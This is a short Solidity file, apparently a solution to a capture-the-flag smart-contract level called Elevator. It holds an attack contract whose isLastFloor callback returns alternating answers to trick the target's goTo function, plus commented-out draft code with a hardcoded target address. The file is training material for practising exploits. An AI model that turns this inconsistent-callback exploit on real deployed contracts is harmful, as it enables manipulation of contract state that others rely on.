// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;


// import {Script} from "forge-std/Script.sol";
// import {console} from "forge-std/console.sol";
import {Elevator,Building} from "z_levels/Elevator.sol";

// contract Attack is  Building{
//     uint32 private count;

//     constructor(){
//         count = 0;
//     }

//     function isLastFloor(uint256 _floor) external  returns (bool){
//         if(count %2 == 0){
//             count++;
//             return false;

//         }
//         else{
//             count++;
//             return true;
//         }
//     }
// }

// contract ElevatorScript is Script{

//     Elevator public elevator = Elevator(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

//     function run() external {
//         vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        
//         vm.stopBroadcast();
//     }
// }

contract ElevatorHack is Building{

    Elevator elevator;
    uint32 private count;

    constructor(address _target){
        elevator = Elevator(_target);
        count = 0;
    }

    function attack() external {
        elevator.goTo(10);
    }

    function isLastFloor(uint256 _floor) external  returns (bool){
        if(count %2 == 0){
            count++;
            return false;

        }
        else{
            count++;
            return true;
        }
    }


}